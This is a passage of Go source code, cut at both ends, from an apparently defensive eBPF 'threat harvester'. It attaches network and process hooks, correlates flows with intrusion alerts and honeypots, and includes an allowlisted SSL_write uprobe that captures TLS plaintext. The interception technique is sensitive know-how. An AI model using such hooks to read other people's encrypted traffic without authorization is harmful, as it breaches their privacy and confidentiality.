	defer m.mu.Unlock()

	m.cfg.Enabled = enabled
	if !enabled {
		h := m.takeBpfHandlesLocked()
		pendingDetach = &h
		m.bpfLoadErr = ""
		return nil
	}
	m.ensureSpoolStorageLocked()
	if err := m.syncOrAttachBpfLocked(); err != nil {
		h := m.takeBpfHandlesLocked()
		pendingDetach = &h
		m.cfg.Enabled = false
		m.bpfLoadErr = err.Error()
		return err
	}
	m.bpfLoadErr = ""
	return nil
}

func (m *ThreatHarvesterManager) UpdateConfig(next ThreatHarvesterConfig) error {
	b, err := json.Marshal(next)
	if err != nil {
		return err
	}
	return m.ApplyConfig(b)
}

type harvesterBpfHandles struct {
	rd       *ringbuf.Reader
	ringDone chan struct{}
	links    []link.Link
	objs     axebpf.ThreatHarvesterObjects
	hasObjs  bool
}

func (m *ThreatHarvesterManager) takeBpfHandlesLocked() harvesterBpfHandles {
	m.objsMu.Lock()
	h := harvesterBpfHandles{
		rd:       m.ringReader,
		ringDone: m.ringDone,
		links:    m.links,
		objs:     m.objs,
		hasObjs:  m.bpfLoaded,
	}
	m.ringReader = nil
	m.ringDone = nil
	m.links = nil
	m.activeHooks = nil
	m.attachedIfs = nil
	m.tcxLinks = make(map[string][]link.Link)
	m.uprobeLinks = make(map[string]link.Link)
	m.uprobeExeIDs = make(map[string]axebpf.ThreatHarvesterHarvesterExeId)
	m.uprobeHookNames = make(map[string]string)
	m.objs = axebpf.ThreatHarvesterObjects{}
	m.bpfLoaded = false
	m.objsMu.Unlock()
	return h
}

func finalizeHarvesterBpfDetach(h harvesterBpfHandles) {
	if h.rd != nil {
		_ = h.rd.Close()
		if h.ringDone != nil {
			<-h.ringDone
		}
	}
	for _, lk := range h.links {
		if lk != nil {
			_ = lk.Close()
		}
	}
	if h.hasObjs {
		_ = h.objs.Close()
	}
}

func (m *ThreatHarvesterManager) resolveAttachInterfacesLocked() []string {
	seen := make(map[string]bool)
	var ifaces []string
	for _, name := range append(append([]string{}, m.cfg.WatchedInterfaces...), m.cfg.FirehoseInterfaces...) {
		clean := strings.TrimSpace(name)
		if clean == "" || seen[clean] {
			continue
		}
		seen[clean] = true
		ifaces = append(ifaces, clean)
	}
	if len(ifaces) == 0 && m.ebpfMgr != nil {
		snap := m.ebpfMgr.GetDataplaneSnapshot(1)
		for _, name := range snap.AttachedInterfaces {
			if name != "" && !seen[name] {
				seen[name] = true
				ifaces = append(ifaces, name)
			}
		}
	}
	if len(ifaces) == 0 {
		netIfs, err := net.Interfaces()
		if err == nil {
			for _, nif := range netIfs {
				if (nif.Flags&net.FlagLoopback) != 0 || (nif.Flags&net.FlagUp) == 0 {
					continue
				}
				if !seen[nif.Name] {
					seen[nif.Name] = true
					ifaces = append(ifaces, nif.Name)
				}
			}
		}
	}
	sort.Strings(ifaces)
	return ifaces
}

// attachTcxLocked attaches TCX ingress+egress on one interface and
// records the links for later reconcile (R4-A-M3). Success is at least
// one direction attached — the initial-attach tolerance: a single bad
// interface must not fail the whole harvester start. An error is
// returned only when both directions fail.
func (m *ThreatHarvesterManager) attachTcxLocked(ifName string) error {
	nif, err := net.InterfaceByName(ifName)
	if err != nil {
		return fmt.Errorf("interface %s not found: %w", ifName, err)
	}
	var attached []link.Link
	var errs []error
	m.objsMu.RLock()
	tcInProg := m.objs.TcHarvesterIngress
	tcEgProg := m.objs.TcHarvesterEgress
	m.objsMu.RUnlock()
	inLk, errIn := link.AttachTCX(link.TCXOptions{
		Interface: nif.Index,
		Program:   tcInProg,
		Attach:    ebpf.AttachTCXIngress,
	})
	if errIn == nil {
		m.links = append(m.links, inLk)
		m.activeHooks = append(m.activeHooks, "tcx_ingress:"+ifName)
		attached = append(attached, inLk)
	} else {
		errs = append(errs, fmt.Errorf("tcx ingress on %s: %w", ifName, errIn))
	}
	egLk, errEg := link.AttachTCX(link.TCXOptions{
		Interface: nif.Index,
		Program:   tcEgProg,
		Attach:    ebpf.AttachTCXEgress,
	})
	if errEg == nil {
		m.links = append(m.links, egLk)
		m.activeHooks = append(m.activeHooks, "tcx_egress:"+ifName)
		attached = append(attached, egLk)
	} else {
		errs = append(errs, fmt.Errorf("tcx egress on %s: %w", ifName, errEg))
	}
	// R5-C-L1: a one-direction attach still succeeds overall, but the
	// failed direction is recorded for status instead of vanishing.
	// (The both-directions-failed case is recorded too; the reconcile
	// path additionally returns it as an error.)
	for _, e := range errs {
		m.recordAttachErrorLocked(e)
	}
	if len(attached) == 0 {
		return errors.Join(errs...)
	}
	m.tcxLinks[ifName] = attached
	m.attachedIfs = append(m.attachedIfs, ifName)
	return nil
}

// recordAttachErrorLocked records a tolerated attach failure for
// status reporting (R5-C-L1). Caller must hold m.mu.
func (m *ThreatHarvesterManager) recordAttachErrorLocked(err error) {
	if err == nil {
		return
	}
	m.attachErrors = append(m.attachErrors, err.Error())
}

// detachTcxLocked closes the TCX links for one interface and drops all
// of its bookkeeping (links, attachedIfs, activeHooks) so a later
// detachBpfLocked never double-closes a link.
func (m *ThreatHarvesterManager) detachTcxLocked(ifName string) error {
	links, ok := m.tcxLinks[ifName]
	if !ok {
		return nil
	}
	var errs []error
	for _, lk := range links {
		if lk == nil {
			continue
		}
		if err := lk.Close(); err != nil {
			errs = append(errs, fmt.Errorf("close tcx link on %s: %w", ifName, err))
		}
		m.removeLinkLocked(lk)
	}
	delete(m.tcxLinks, ifName)
	m.attachedIfs = removeStrings(m.attachedIfs, ifName)
	m.activeHooks = removeStrings(m.activeHooks, "tcx_ingress:"+ifName, "tcx_egress:"+ifName)
	return errors.Join(errs...)
}

func (m *ThreatHarvesterManager) removeUnusedUprobeExeIDLocked(id axebpf.ThreatHarvesterHarvesterExeId) {
	for _, existing := range m.uprobeExeIDs {
		if existing == id {
			return
		}
	}
	m.objsMu.RLock()
	defer m.objsMu.RUnlock()
	if m.objs.HarvesterUprobeAllowlist == nil {
		return
	}
	_ = m.objs.HarvesterUprobeAllowlist.Delete(&id)
}

func (m *ThreatHarvesterManager) syncUprobeAllowlistMapLocked() error {
	m.objsMu.RLock()
	defer m.objsMu.RUnlock()
	if m.objs.HarvesterUprobeAllowlist == nil {
		return fmt.Errorf("harvester uprobe allowlist map is not loaded")
	}
	desired := make(map[axebpf.ThreatHarvesterHarvesterExeId]bool, len(m.uprobeExeIDs))
	for _, id := range m.uprobeExeIDs {
		desired[id] = true
		v := uint8(1)
		if err := m.objs.HarvesterUprobeAllowlist.Put(&id, &v); err != nil {
			return fmt.Errorf("harvester uprobe allowlist map insert (dev=%d ino=%d): %w", id.Dev, id.Ino, err)
		}
	}
	var stale []axebpf.ThreatHarvesterHarvesterExeId
	it := m.objs.HarvesterUprobeAllowlist.Iterate()
	var iterKey axebpf.ThreatHarvesterHarvesterExeId
	var iterVal uint8
	for it.Next(&iterKey, &iterVal) {
		if !desired[iterKey] {
			stale = append(stale, iterKey)
		}
	}
	if err := it.Err(); err != nil {
		return fmt.Errorf("harvester uprobe allowlist map iterate: %w", err)
	}
	for _, k := range stale {
		if err := m.objs.HarvesterUprobeAllowlist.Delete(&k); err != nil {
			return fmt.Errorf("harvester uprobe allowlist map delete (dev=%d ino=%d): %w", k.Dev, k.Ino, err)
		}
	}
	return nil
}

// attachTlsUprobeLocked attaches the guarded SSL_write uprobe for one
// allowlisted binary, populates its canonical (s_dev, i_ino) in the in-kernel
// uprobe allowlist map, and records it for reconcile. A binary the policy
// excludes is skipped silently (nil) — that is a policy decision, not
// an attach failure.
func (m *ThreatHarvesterManager) attachTlsUprobeLocked(candidate string) error {
	if !IsBinaryAllowedForTlsUprobe(candidate, filepath.Base(candidate), m.cfg.TlsUprobeAllowlist, false, m.cfg.AutoHoneypotTlsUprobes) {
		return nil
	}
	resolved, err := filepath.EvalSymlinks(strings.TrimSpace(candidate))
	if err != nil || resolved == "" {
		return fmt.Errorf("resolve executable %s for TLS uprobe: %w", candidate, err)
	}
	if isExcludedUprobePath(resolved) {
		return nil
	}
	exeID, err := ResolveExecutableID(resolved)
	if err != nil {
		return fmt.Errorf("resolve executable ID %s for TLS uprobe: %w", resolved, err)
	}
	harvExeID := axebpf.ThreatHarvesterHarvesterExeId{Dev: exeID.Dev, Ino: exeID.Ino}
	m.objsMu.RLock()
	if m.objs.HarvesterUprobeAllowlist == nil {
		m.objsMu.RUnlock()
		return fmt.Errorf("harvester uprobe allowlist map is not loaded")
	}
	allowVal := uint8(1)
	if err := m.objs.HarvesterUprobeAllowlist.Put(&harvExeID, &allowVal); err != nil {
		m.objsMu.RUnlock()
		return fmt.Errorf("populate harvester uprobe allowlist for %s: %w", resolved, err)
	}
	uprobeProg := m.objs.UprobeHarvesterSslWrite
	m.objsMu.RUnlock()

	ex, err := link.OpenExecutable(resolved)
	if err != nil {
		m.removeUnusedUprobeExeIDLocked(harvExeID)
		return fmt.Errorf("open executable %s for TLS uprobe: %w", resolved, err)
	}
	up, err := ex.Uprobe("SSL_write", uprobeProg, nil)
	if err != nil {
		m.removeUnusedUprobeExeIDLocked(harvExeID)
		return fmt.Errorf("attach SSL_write uprobe on %s: %w", resolved, err)
	}
	hookName := "uprobe/SSL_write:" + filepath.Base(resolved)
	m.links = append(m.links, up)
	m.activeHooks = append(m.activeHooks, hookName)
	m.uprobeLinks[candidate] = up
	m.uprobeExeIDs[candidate] = harvExeID
	m.uprobeHookNames[candidate] = hookName
	return nil
}

// detachTlsUprobeLocked closes the SSL_write uprobe for one binary, removes its
// (s_dev, i_ino) from the in-kernel allowlist if unreferenced, and drops bookkeeping.
func (m *ThreatHarvesterManager) detachTlsUprobeLocked(candidate string) error {
	up, ok := m.uprobeLinks[candidate]
	if !ok {
		return nil
	}
	err := up.Close()
	m.removeLinkLocked(up)
	delete(m.uprobeLinks, candidate)
	if hookName, hasHook := m.uprobeHookNames[candidate]; hasHook {
		m.activeHooks = removeStrings(m.activeHooks, hookName)
		delete(m.uprobeHookNames, candidate)
	} else {
		m.activeHooks = removeStrings(m.activeHooks, "uprobe/SSL_write:"+filepath.Base(candidate))
	}
	if exeID, hasID := m.uprobeExeIDs[candidate]; hasID {
		delete(m.uprobeExeIDs, candidate)
		m.removeUnusedUprobeExeIDLocked(exeID)
	}
	if err != nil {
		return fmt.Errorf("close TLS uprobe on %s: %w", candidate, err)
	}
	return nil
}

// removeLinkLocked drops one link from the master list (used by the
// reconcile detaches so detachBpfLocked never closes it twice).
func (m *ThreatHarvesterManager) removeLinkLocked(target link.Link) {
	if target == nil {
		return
	}
	kept := make([]link.Link, 0, len(m.links))
	for _, lk := range m.links {
		if lk != target {
			kept = append(kept, lk)
		}
	}
	m.links = kept
}

func removeStrings(list []string, drop ...string) []string {
	if len(drop) == 0 {
		return list
	}
	dropSet := make(map[string]bool, len(drop))
	for _, d := range drop {
		dropSet[d] = true
	}
	kept := make([]string, 0, len(list))
	for _, s := range list {
		if !dropSet[s] {
			kept = append(kept, s)
		}
	}
	return kept
}

// reconcileBpfAttachmentsLocked re-syncs TCX interfaces and TLS uprobes
// with the current config after the first attach (R4-A-M3): attach TCX
// on newly listed interfaces, detach from removed ones, and do the
// same for the TLS uprobe allowlist. The ringbuf reader is bound to
// the loaded objects, which persist across a reconcile, so it keeps
// flowing untouched. Any attach/detach failure is returned instead of
// nil so ApplyConfig can report it.
func (m *ThreatHarvesterManager) reconcileBpfAttachmentsLocked() error {
	var errs []error

	desiredIfs := m.resolveAttachInterfacesLocked()
	desiredSet := make(map[string]bool, len(desiredIfs))
	for _, ifName := range desiredIfs {
		desiredSet[ifName] = true
	}
	for ifName := range m.tcxLinks {
		if !desiredSet[ifName] {
			if err := m.detachTcxLocked(ifName); err != nil {
				errs = append(errs, err)
			}
		}
	}
	for _, ifName := range desiredIfs {
		if _, ok := m.tcxLinks[ifName]; !ok {
			if err := m.attachTcxLocked(ifName); err != nil {
				errs = append(errs, err)
			}
		}
	}

	desiredUprobes := make(map[string]bool)
	if m.cfg.EnableTlsUprobes {
		for _, candidate := range m.cfg.TlsUprobeAllowlist {
			desiredUprobes[candidate] = true
		}
	}
	for candidate := range m.uprobeLinks {
		if !desiredUprobes[candidate] {
			if err := m.detachTlsUprobeLocked(candidate); err != nil {
				errs = append(errs, err)
			}
		}
	}
	for candidate := range desiredUprobes {
		if _, ok := m.uprobeLinks[candidate]; !ok {
			if err := m.attachTlsUprobeLocked(candidate); err != nil {
				errs = append(errs, err)
			}
		}
	}

	return errors.Join(errs...)
}

func (m *ThreatHarvesterManager) buildRuntimeCfgLocked() axebpf.ThreatHarvesterHarvesterRuntimeCfg {
	firehoseFlag := uint8(0)
	if m.cfg.CaptureMode == "firehose" || len(m.cfg.FirehoseInterfaces) > 0 {
		firehoseFlag = 1
	}
	dropTier1 := uint8(0)
	if m.backpressureActive.Load() {
		dropTier1 = 1
	}
	sampleMod := uint32(200)
	if m.cfg.BenignSampleRate > 0 {
		inv := int(math.Round(1.0 / m.cfg.BenignSampleRate))
		if inv < 1 {
			inv = 1
		}
		sampleMod = uint32(inv)
	}
	return axebpf.ThreatHarvesterHarvesterRuntimeCfg{
		Enabled:               1,
		FirehoseMode:          firehoseFlag,
		DropTier1Backpressure: dropTier1,
		MaxFlowPayloadBytes:   uint32(m.cfg.MaxPayloadBytes),
		BenignSampleMod:       sampleMod,
	}
}

func (m *ThreatHarvesterManager) syncRuntimeCfgMap() {
	m.mu.RLock()
	if !m.bpfLoaded || !m.cfg.Enabled {
		m.mu.RUnlock()
		return
	}
	rtCfg := m.buildRuntimeCfgLocked()
	m.mu.RUnlock()

	m.objsMu.RLock()
	defer m.objsMu.RUnlock()
	if m.objs.HarvesterCfgMap == nil {
		return
	}
	zero := uint32(0)
	_ = m.objs.HarvesterCfgMap.Put(&zero, &rtCfg)
}

func (m *ThreatHarvesterManager) syncOrAttachBpfLocked() error {
	if os.Geteuid() != 0 || (strings.TrimSpace(os.Getenv("AXONWALL_RUNTIME_MODE")) == "dev" && strings.TrimSpace(os.Getenv("AXONWALL_DEV_EBPF")) != "1") {
		return errHarvesterBpfUnavailable
	}

	initialAttach := !m.bpfLoaded
	if initialAttach {
		var objs axebpf.ThreatHarvesterObjects
		if err := axebpf.LoadThreatHarvesterObjects(&objs, nil); err != nil {
			return fmt.Errorf("LoadThreatHarvesterObjects: %w", err)
		}
		m.objsMu.Lock()
		m.objs = objs
		m.bpfLoaded = true
		m.objsMu.Unlock()
		// R5-C-L1: a fresh initial attach recomputes the tolerated
		// failure record. The tolerance itself is unchanged (a single
		// bad interface / tracepoint must not fail the whole
		// harvester start) — but the failure is now logged and kept
		// in m.attachErrors for SnapshotStatus instead of vanishing.
		m.attachErrors = nil

		// Attach sched_process_exec & sys_enter_memfd_create tracepoints
		m.objsMu.RLock()
		tpExecProg := m.objs.TpHarvesterExec
		tpMemfdProg := m.objs.TpHarvesterMemfd
		m.objsMu.RUnlock()
		if tpExec, err := link.Tracepoint("sched", "sched_process_exec", tpExecProg, nil); err == nil {
			m.links = append(m.links, tpExec)
			m.activeHooks = append(m.activeHooks, "tracepoint/sched/sched_process_exec")
		} else {
			log.Printf("[threat-harvester] initial attach: tracepoint sched/sched_process_exec failed (exec context unavailable): %v", err)
			m.recordAttachErrorLocked(fmt.Errorf("tracepoint sched/sched_process_exec: %w", err))
		}
		if tpMemfd, err := link.Tracepoint("syscalls", "sys_enter_memfd_create", tpMemfdProg, nil); err == nil {
			m.links = append(m.links, tpMemfd)
			m.activeHooks = append(m.activeHooks, "tracepoint/syscalls/sys_enter_memfd_create")
		} else {
			log.Printf("[threat-harvester] initial attach: tracepoint syscalls/sys_enter_memfd_create failed: %v", err)
			m.recordAttachErrorLocked(fmt.Errorf("tracepoint syscalls/sys_enter_memfd_create: %w", err))
		}

		// Attach TCX ingress + egress across active/watched interfaces
		for _, ifName := range m.resolveAttachInterfacesLocked() {
			// Initial-attach tolerance: a single bad interface
			// must not fail the whole harvester start (the
			// reconcile path below is strict instead). A
			// both-directions failure is logged and recorded;
			// a one-direction failure is recorded inside
			// attachTcxLocked (R5-C-L1).
			if err := m.attachTcxLocked(ifName); err != nil {
				log.Printf("[threat-harvester] initial attach: TCX attach on %s failed: %v", ifName, err)
			}
		}

		// Guarded optional TLS uprobe attachment (only allowlisted binaries, never control-plane daemons)
		if m.cfg.EnableTlsUprobes {
			for _, candidate := range m.cfg.TlsUprobeAllowlist {
				_ = m.attachTlsUprobeLocked(candidate)
			}
		}
	} else {
		// R4-A-M3: the attach block used to run only on first
		// attach, so a later ApplyConfig/UpdateConfig that changed
		// the watched interfaces updated only the runtime map
		// while new interfaces were never harvested and old ones
		// never detached. Reconcile the live attachments with the
		// current config; failures are returned, not swallowed.
		if err := m.reconcileBpfAttachmentsLocked(); err != nil {
			return err
		}
	}

	// Update runtime config map
	zero := uint32(0)
	rtCfg := m.buildRuntimeCfgLocked()
	var cfgErr error
	m.objsMu.RLock()
	if m.objs.HarvesterCfgMap == nil {
		cfgErr = fmt.Errorf("harvester runtime cfg map is not loaded")
	} else {
		cfgErr = m.objs.HarvesterCfgMap.Put(&zero, &rtCfg)
	}
	m.objsMu.RUnlock()
	if cfgErr != nil {
		if initialAttach {
			finalizeHarvesterBpfDetach(m.takeBpfHandlesLocked())
		}
		return cfgErr
	}

	// Sync dark ports map. R4-A-M3: the insert error used to be
	// discarded (`_ = ...Put(...)`), so a failed canary-port insert
	// was invisible; it is now returned, and ports removed from the
	// config are deleted from the map instead of lingering.
	var darkErr error
	m.objsMu.RLock()
	darkMap := m.objs.HarvesterDarkPorts
	if darkMap == nil {
		darkErr = fmt.Errorf("harvester dark-port map is not loaded")
	} else {
		desiredPorts := make(map[uint16]bool, len(m.cfg.CanaryPorts))
		for _, port := range m.cfg.CanaryPorts {
			if port > 0 && port <= 65535 {
				p := uint16(port)
				desiredPorts[p] = true
				v := uint8(1)
				if err := darkMap.Put(&p, &v); err != nil {
					darkErr = fmt.Errorf("harvester dark-port map insert for port %d: %w", port, err)
					break
				}
			}
		}
		if darkErr == nil {
			var stalePorts []uint16
			it := darkMap.Iterate()
			var iterKey uint16
			var iterVal uint8
			for it.Next(&iterKey, &iterVal) {
				if !desiredPorts[iterKey] {
					stalePorts = append(stalePorts, iterKey)
				}
			}
			if err := it.Err(); err != nil {
				darkErr = fmt.Errorf("harvester dark-port map iterate: %w", err)
			} else {
				for _, p := range stalePorts {
					if err := darkMap.Delete(&p); err != nil {
						darkErr = fmt.Errorf("harvester dark-port map delete for port %d: %w", p, err)
						break
					}
				}
			}
		}
	}
	m.objsMu.RUnlock()
	if darkErr != nil {
		if initialAttach {
			finalizeHarvesterBpfDetach(m.takeBpfHandlesLocked())
		}
		return darkErr
	}

	if err := m.syncUprobeAllowlistMapLocked(); err != nil {
		if initialAttach {
			finalizeHarvesterBpfDetach(m.takeBpfHandlesLocked())
		}
		return err
	}

	if initialAttach {
		m.objsMu.RLock()
		eventsMap := m.objs.HarvesterEvents
		m.objsMu.RUnlock()
		rd, err := ringbuf.NewReader(eventsMap)
		if err != nil {
			finalizeHarvesterBpfDetach(m.takeBpfHandlesLocked())
			return fmt.Errorf("ringbuf.NewReader: %w", err)
		}
		ringDone := make(chan struct{})
		m.objsMu.Lock()
		m.ringReader = rd
		m.ringDone = ringDone
		m.objsMu.Unlock()
		go m.consumeRingbufLoop(rd, ringDone)
	}
	return nil
}

func (m *ThreatHarvesterManager) consumeRingbufLoop(rd *ringbuf.Reader, done chan struct{}) {
	defer close(done)
	if rd == nil {
		return
	}
	evSize := binary.Size(axebpf.ThreatHarvesterHarvesterRingEvent{})
	for {
		rec, err := rd.Read()
		if err != nil {
			if errors.Is(err, ringbuf.ErrClosed) {
				return
			}
			continue
		}
		if len(rec.RawSample) < evSize {
			continue
		}
		var ev axebpf.ThreatHarvesterHarvesterRingEvent
		if err := binary.Read(bytes.NewReader(rec.RawSample), binary.LittleEndian, &ev); err != nil {
			continue
		}
		m.ingestRingEvent(&ev)
	}
}

func uint32ToIPv4(raw uint32) string {
	var b [4]byte
	binary.LittleEndian.PutUint32(b[:], raw)
	return net.IP(b[:]).String()
}

func (m *ThreatHarvesterManager) ingestRingEvent(ev *axebpf.ThreatHarvesterHarvesterRingEvent) {
	now := time.Now().UTC()
	comm := cBytesToString(ev.Comm[:])
	sni := cBytesToString(ev.Sni[:])

	syncCfgNeeded := false
	defer func() {
		if syncCfgNeeded {
			m.syncRuntimeCfgMap()
		}
	}()

	m.pendingMu.Lock()
	defer m.pendingMu.Unlock()

	if len(m.pendingFlows) > maxPendingHarvesterFlows*9/10 {
		if !m.backpressureActive.Swap(true) {
			syncCfgNeeded = true
		}
		m.backpressureCooloff = now.Add(10 * time.Second)
	}

	if ev.EventType == harvesterEvtProcExec || ev.EventType == harvesterEvtProcMemfd {
		memfd := ev.EventType == harvesterEvtProcMemfd || (ev.AnomalyFlags&harvesterAnomMemfdProc) != 0
		m.recentProcCgs[ev.CgroupId] = procContextMeta{
			comm:      comm,
			pid:       ev.Pid,
			memfd:     memfd,
			updatedAt: now,
		}
		// Hunt S3-16: hard cap. The old prune only removed
		// entries older than 2 minutes, so an exec flood with
		// distinct cgroup IDs grew the map without bound inside
		// that window. Prune expired first, then evict arbitrary
		// entries (map iteration order) until under the cap.
		if len(m.recentProcCgs) > maxRecentProcCgs {
			for k, v := range m.recentProcCgs {
				if now.Sub(v.updatedAt) > 2*time.Minute {
					delete(m.recentProcCgs, k)
				}
			}
			for k := range m.recentProcCgs {
				if len(m.recentProcCgs) <= maxRecentProcCgs {
					break
				}
				delete(m.recentProcCgs, k)
			}
		}
		return
	}

	key := fmt.Sprintf("%d:%s:%d->%s:%d/%d", ev.SocketCookie, uint32ToIPv4(ev.SrcV4), ev.SrcPort, uint32ToIPv4(ev.DstV4), ev.DstPort, ev.Proto)
	if ev.EventType == harvesterEvtTlsCleartext {
		key = fmt.Sprintf("uprobe:%d:%d:%d", ev.Pid, ev.Tid, ev.CgroupId)
	}
	rec, ok := m.pendingFlows[key]
	// Hunt S3-8: the pending-flow cap applies to NEW flows only.
	// Checking it before the key lookup dropped updates to flows
	// already being tracked whenever the table was full.
	if !ok && len(m.pendingFlows) >= maxPendingHarvesterFlows {
		return
	}
	if !ok {
		rec = &pendingFlowRecord{
			key: axebpf.ThreatHarvesterHarvesterFlowKey{
				SrcV4:   ev.SrcV4,
				DstV4:   ev.DstV4,
				SrcPort: ev.SrcPort,
				DstPort: ev.DstPort,
				Proto:   ev.Proto,
				Family:  4,
			},
			firstSeen: now,
		}
		m.pendingFlows[key] = rec
	}
	rec.lastSeen = now
	rec.socketCookie = ev.SocketCookie
	if ev.CgroupId != 0 {
		rec.cgroupID = ev.CgroupId
	}
	if ev.Pid != 0 && rec.procPid == 0 {
		rec.procPid = ev.Pid
	}
	if ev.Tid != 0 && rec.procTid == 0 {
		rec.procTid = ev.Tid
	}
	if comm != "" && rec.procComm == "" {
		rec.procComm = comm
	}
	if rec.cgroupID != 0 {
		if ctxMeta, exists := m.recentProcCgs[rec.cgroupID]; exists {
			if rec.procComm == "" {
				rec.procComm = ctxMeta.comm
				rec.procPid = ctxMeta.pid
			}
			if ctxMeta.memfd {
				rec.memfdExec = true
			}
		}
	}
	if ev.PktCount > rec.pktCount {
		rec.pktCount = ev.PktCount
	}
	if ev.ByteCount > rec.byteCount {
		rec.byteCount = ev.ByteCount
	}
	rec.pktSizes = ev.PktSizes
	rec.iatUs = ev.IatUs
	if rec.ja4t == "" {
		opts := ev.TcpOptions[:]
		if int(ev.TcpOptionsLen) < len(opts) {
			opts = opts[:ev.TcpOptionsLen]
		}
		// Only a seen client SYN yields a JA4T; formatJA4T
		// returns "" otherwise.
		rec.ja4t = formatJA4T(ev.TcpWindow, opts, ev.TcpMss, ev.TcpWscale, ev.TcpOptionFlags)
	}
	if sni != "" && rec.sni == "" {
		rec.sni = sni
	}
	if (ev.AnomalyFlags & harvesterAnomDarkPort) != 0 {
		rec.darkPortHit = true
	}
	if (ev.AnomalyFlags & harvesterAnomWatchlistHit) != 0 {
		rec.watchlistHit = true
	}
	if (ev.AnomalyFlags & harvesterAnomDnsEntropy) != 0 {
		rec.dnsEntropyHigh = true
	}
	if (ev.AnomalyFlags & harvesterAnomFirehose) != 0 {
		rec.firehose = true
	}
	if ev.EventType == harvesterEvtTlsCleartext {
		rec.tlsCleartext = true
	}

	if ev.PayloadLen > 0 {
		plen := int(ev.PayloadLen)
		if plen > len(ev.Payload) {
			plen = len(ev.Payload)
		}
		// Parse DNS/TLS feature evidence from the raw bytes;
		// the scrubbed string below mangles binary sections.
		rec.observeDnsPayload(ev.Payload[:plen])
		if rec.key.Proto == harvesterProtoTCP {
			rec.observeTlsPayload(ev.Payload[:plen])
		}
		// Feature-only payloads (ordinary DNS, benign TLS
		// ClientHello) are parsed above and discarded: storing
		// them would turn feature enrichment into payload
		// capture for every DNS/TLS flow. A payload is stored
		// only when the flow was independently escalated
		// (dark port, watchlist, firehose, DNS hint, memfd) or
		// arrived via the guarded TLS uprobe.
		featureOnly := ev.AnomalyFlags&harvesterAnomFeaturePayload != 0 &&
			ev.AnomalyFlags&(harvesterAnomDarkPort|harvesterAnomWatchlistHit|
				harvesterAnomFirehose|harvesterAnomDnsEntropy|harvesterAnomMemfdProc) == 0 &&
			ev.EventType != harvesterEvtTlsCleartext
		if !featureOnly {
			rawSlice := string(ev.Payload[:plen])
			scrubbed, reds := ScrubThreatPayload(rawSlice)
			rec.redactions += reds
			if rec.payloadBuf.Len() < 4096 {
				rec.payloadBuf.WriteString(scrubbed)
			}
		}
	}
}

func (m *ThreatHarvesterManager) correlationLoop() {
	ticker := time.NewTicker(3 * time.Second)
	defer ticker.Stop()
	for {
		select {
		case <-m.stopCh:
			return
		case <-ticker.C:
			m.FlushReadyFlows(false)
		}
	}
}

// FlushReadyFlows correlates completed/expired pending flows against Gold and Silver
// on-box oracles and materializes dual-track episodes + quota enforcement.
//
// R4-A-L7: RecordEpisode failures are counted and surfaced (returned
// as the second value, logged with the first error, and accumulated in
// Stats.RecordFailures) instead of silently under-reporting `created`.
func (m *ThreatHarvesterManager) FlushReadyFlows(forceAll bool) (created, failed int) {
	m.mu.RLock()
	cfg := m.cfg
	m.mu.RUnlock()

	window := time.Duration(cfg.CorrelationWindowSec) * time.Second
	if window <= 0 {
		window = 45 * time.Second
	}

	now := time.Now().UTC()
	var ready []*pendingFlowRecord

	bpCleared := false
	m.pendingMu.Lock()
	if m.backpressureActive.Load() && now.After(m.backpressureCooloff) {
		m.backpressureActive.Store(false)
		bpCleared = true
	}
	for k, rec := range m.pendingFlows {
		if forceAll || now.Sub(rec.firstSeen) >= window || now.Sub(rec.lastSeen) >= 15*time.Second {
			ready = append(ready, rec)
			delete(m.pendingFlows, k)
		}
	}
	m.pendingMu.Unlock()
	if bpCleared {
		m.syncRuntimeCfgMap()
	}

	if len(ready) == 0 {
		return 0, 0
	}

	eveAlerts := m.readRecentSuricataAlerts()
	xdpBlocked := make(map[string]bool)
	if m.ebpfMgr != nil {
		for _, blk := range m.ebpfMgr.GetDataplaneSnapshot(100).ActiveBlocks {
			xdpBlocked[blk.IP] = true
		}
	}
	honeypotSources := make(map[string]bool)
	if m.mcpMgr != nil {
		for _, lease := range m.mcpMgr.ListLeases() {
			if lease.Kind == "redirect" && lease.NormalizedTarget != "" {
				honeypotSources[lease.NormalizedTarget] = true
			}
		}
	}
	lsmPidHit := make(map[uint32]bool)
	if m.lsmMgr != nil {
		_, _, _, evs := m.lsmMgr.Snapshot()
		for _, le := range evs {
			if le.Blocked {
				lsmPidHit[le.PID] = true
			}
		}
	}
	soarBlocked := make(map[string]bool)
	if m.vigilanteMgr != nil {
		for _, rec := range m.vigilanteMgr.ListBlockedIPs() {
			soarBlocked[rec.IP] = true
		}
	}

	// Tunneling volume may span flow records (fresh socket per
	// query), so aggregate suspicious DNS queries per src->dst
	// pair across this flush batch before labelling.
	suspiciousDnsByPair := make(map[string]int)
	for _, rec := range ready {
		if rec.dnsSuspiciousName() {
			pair := uint32ToIPv4(rec.key.SrcV4) + "->" + uint32ToIPv4(rec.key.DstV4)
			suspiciousDnsByPair[pair] += rec.dnsQueries
		}
	}

	created = 0
	var firstErr error
	for idx, rec := range ready {
		srcIP := uint32ToIPv4(rec.key.SrcV4)
		dstIP := uint32ToIPv4(rec.key.DstV4)

		var oracles []string
		var mitre []string
		gold := false
		silver := false

		if rec.darkPortHit {
			// Hunt S3-2/S3-9: a dark-port hit is wire-only
			// evidence with a spoofable source. It earns silver,
			// never gold (and therefore never a pin): spoofed
			// SYNs to canary ports previously minted pinned
			// gold episodes that quota eviction could not
			// reclaim, filling the spool. Gold requires host /
			// honeypot corroboration below.
			silver = true
			oracles = append(oracles, "canary_dark_port")
			mitre = append(mitre, "T1046")
		}
		if honeypotSources[srcIP] {
			gold = true
			oracles = append(oracles, "mcp_dnat_honeypot")
			mitre = append(mitre, "T1190")
		}
		if lsmPidHit[rec.procPid] && rec.procPid > 0 {
			gold = true
			oracles = append(oracles, "lsm_guard_eperm")
			mitre = append(mitre, "T1014")
		}
		if rec.memfdExec {
			silver = true
			oracles = append(oracles, "ebpf_memfd_fileless")
			mitre = append(mitre, "T1620")
		}
		if sid, ok := eveAlerts[srcIP]; ok {
			silver = true
			oracles = append(oracles, "suricata_sid:"+sid)
			mitre = append(mitre, "T1190")
		}
		if xdpBlocked[srcIP] || soarBlocked[srcIP] {
			silver = true
			oracles = append(oracles, "xdp_soar_blocklist")
		}
		// The eBPF dns-entropy flag (rec.dnsEntropyHigh) is only a
		// hint; the oracle fires solely on userspace-verified
		// tunneling evidence. Ordinary DNS to a resolver — and any
		// flow whose payload was never captured — must not be
		// labelled silver_malicious.
		if dnsTunnelingOracle(rec, dstIP, suspiciousDnsByPair[srcIP+"->"+dstIP]) {
			silver = true
